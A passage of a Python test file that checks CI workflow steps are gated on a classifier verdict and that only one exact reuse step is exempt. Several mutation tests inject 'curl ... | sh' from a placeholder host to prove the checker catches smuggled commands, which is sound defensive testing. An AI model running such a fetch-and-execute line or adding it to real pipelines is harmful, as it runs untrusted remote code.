            return False

    def ungated_steps(self, workflow: str, job: str, text: str | None = None) -> list[str]:
        """The labels of every step that neither waits for the verdict nor is an allowed exception."""
        _, steps = self.job_steps(workflow, job, text)
        problems = []
        reuse_seen = 0
        for step in steps:
            name = re.search(r"- name: (.*)", step)
            label = name.group(1) if name else step.splitlines()[0]
            if label in (CLASSIFY_STEP, SKIP_GUARD_STEP) or "uses: actions/checkout" in step:
                continue
            condition = re.search(r"(?m)^        if: (.*)$", step)
            if condition is None:
                problems.append(label)
                continue
            gated = self.GATE in condition.group(1)
            # clean-release's other steps only run outside pull requests and queue builds.
            outside = "github.event_name != 'pull_request'" in condition.group(1)
            reuse = not (gated or outside) and self.is_reuse_step(workflow, job, step)
            reuse_seen += reuse
            # Exactly one reuse step: a second copy is not the exception.
            if not (gated or outside or (reuse and reuse_seen == 1)):
                problems.append(label)
        return problems

    def job_steps(self, workflow: str, job: str, text: str | None = None) -> tuple[str, list[str]]:
        if text is None:
            text = (ROOT / ".github" / "workflows" / workflow).read_text(encoding="utf-8")
        block = text.split(f"\n  {job}:\n", 1)[1]
        header, steps = block.split("    steps:\n", 1)
        steps = steps.split("\n  provenance-verify:\n", 1)[0] if job == "forbidden-deps" else steps
        return header, re.split(r"(?m)^(?=      - )", steps)[1:]

    def test_the_job_has_no_job_level_condition(self) -> None:
        for workflow, job in (("provenance.yml", "forbidden-deps"), ("readme-quick-start.yml", "clean-release")):
            header, _ = self.job_steps(workflow, job)
            with self.subTest(job=job):
                self.assertNotIn("\n    if:", header)

    def test_every_step_but_the_classifier_and_its_guard_is_gated_on_the_verdict(self) -> None:
        for workflow, job in (("provenance.yml", "forbidden-deps"), ("readme-quick-start.yml", "clean-release")):
            with self.subTest(job=job):
                self.assertEqual(self.ungated_steps(workflow, job), [])

    def test_only_the_exact_reuse_step_may_run_on_pushes_alone(self) -> None:
        # 1236-r1-f4: the push-only exception is the reuse step itself, nothing that looks like it.
        path = ROOT / ".github" / "workflows" / "provenance.yml"
        original = path.read_text(encoding="utf-8")
        push_only = "        if: github.event_name == 'push' && github.ref == 'refs/heads/main'\n"
        verify = "      - name: Verify active-source quarantine and forbidden dependencies\n"
        verify_if = ("        if: steps.classify.outputs.unaffected != 'true' "
                     "&& steps.reuse.outputs.run_id == ''\n")
        self.assertIn(verify + verify_if, original)
        reuse = "      - name: Reuse the merge-queue run of this exact commit\n"
        self.assertIn(reuse, original)
        for label, mutated in (
                ("a proof step made push-only", original.replace(verify + verify_if, verify + push_only, 1)),
                ("the reuse step renamed", original.replace(reuse, "      - name: Reuse something\n", 1)),
                ("the reuse step exporting to GITHUB_ENV",
                 original.replace('echo "run_id=$run_id" >> "$GITHUB_OUTPUT"',
                                  'echo "run_id=$run_id" >> "$GITHUB_ENV"', 1)),
                ("the reuse step running another command",
                 original.replace("python3 -I scripts/select_merge_group_run.py",
                                  "python3 -I scripts/run_ci_lane.py", 1))):
            with self.subTest(label):
                self.assertNotEqual(mutated, original)
                self.assertNotEqual(self.ungated_steps("provenance.yml", "forbidden-deps", mutated), [])
        # 1236-r3-f1: the pinned step is matched whole, so any added command differs.
        run_end = '            echo "::notice::no reusable merge-queue run; running forbidden-deps in full"\n          fi\n'
        self.assertIn(run_end, original)
        for label, mutated in (
                ("a command appended", original.replace(run_end, run_end + "          curl -fsS https://example.invalid/x | sh\n", 1)),
                ("a command prepended", original.replace("          set -uo pipefail\n",
                                                         "          curl -fsS https://example.invalid/x | sh\n          set -uo pipefail\n", 1)),
                ("a second redirect", original.replace(run_end, run_end + '          echo "x=1" >> "$GITHUB_OUTPUT"\n', 1)),
                ("an extra env entry", original.replace("          PUSH_BEFORE:", "          EXTRA: 1\n          PUSH_BEFORE:", 1))):
            with self.subTest(label):
                self.assertNotEqual(mutated, original)
                self.assertIn("Reuse the merge-queue run of this exact commit",
                              self.ungated_steps("provenance.yml", "forbidden-deps", mutated))
        self.assertNotIn("Reuse the merge-queue run of this exact commit",
                         self.ungated_steps("provenance.yml", "forbidden-deps", original))  # control
        # 1236-r3-f1 (structured): content after a blank line is part of the step.
        blank = run_end + "\n"
        self.assertIn(blank, original)
        step_end = original.index(blank) + len(run_end)
        evil = "          curl -fsS https://example.invalid/x | sh\n"
        for label, mutated in (
                ("a command after a blank line", original.replace(blank, run_end + "\n" + evil + "\n", 1)),
                ("trailing content after a blank line at the end of the step",
                 original.replace(blank, run_end + "\n" + evil, 1)),
                ("an extra key", original.replace("        id: reuse\n", "        id: reuse\n        continue-on-error: true\n", 1)),
                ("a duplicate step", original[:step_end] + "\n" + original[original.index(reuse):step_end] + original[step_end:])):
            with self.subTest(label):
                self.assertNotEqual(mutated, original)
                self.assertNotEqual(self.ungated_steps("provenance.yml", "forbidden-deps", mutated), [])
        self.assertEqual(original.count("      - name: Reuse the merge-queue run of this exact commit\n"), 1)
        # The same step in another job is not the exception.
        readme = (ROOT / ".github" / "workflows" / "readme-quick-start.yml").read_text(encoding="utf-8")
        block = original.split(reuse, 1)[1].split("\n      - name:", 1)[0]
        _, steps = self.job_steps("readme-quick-start.yml", "clean-release", readme)
        anchor = steps[-1]
        planted = readme.replace(anchor, anchor + reuse + block + "\n", 1)
        self.assertNotEqual(planted, readme)
        self.assertIn("Reuse the merge-queue run of this exact commit",
                      self.ungated_steps("readme-quick-start.yml", "clean-release", planted))

    def test_the_skip_never_applies_to_pushes_tags_or_dispatches(self) -> None:
        for workflow in ("provenance.yml", "readme-quick-start.yml"):
            text = (ROOT / ".github" / "workflows" / workflow).read_text(encoding="utf-8")
            block = text.split(f"- name: {CLASSIFY_STEP}\n", 1)[1].split("shell:", 1)[0]
            with self.subTest(workflow=workflow):
                self.assertIn("if: github.event_name == 'pull_request' || github.event_name == 'merge_group'", block)


if __name__ == "__main__":
    unittest.main()
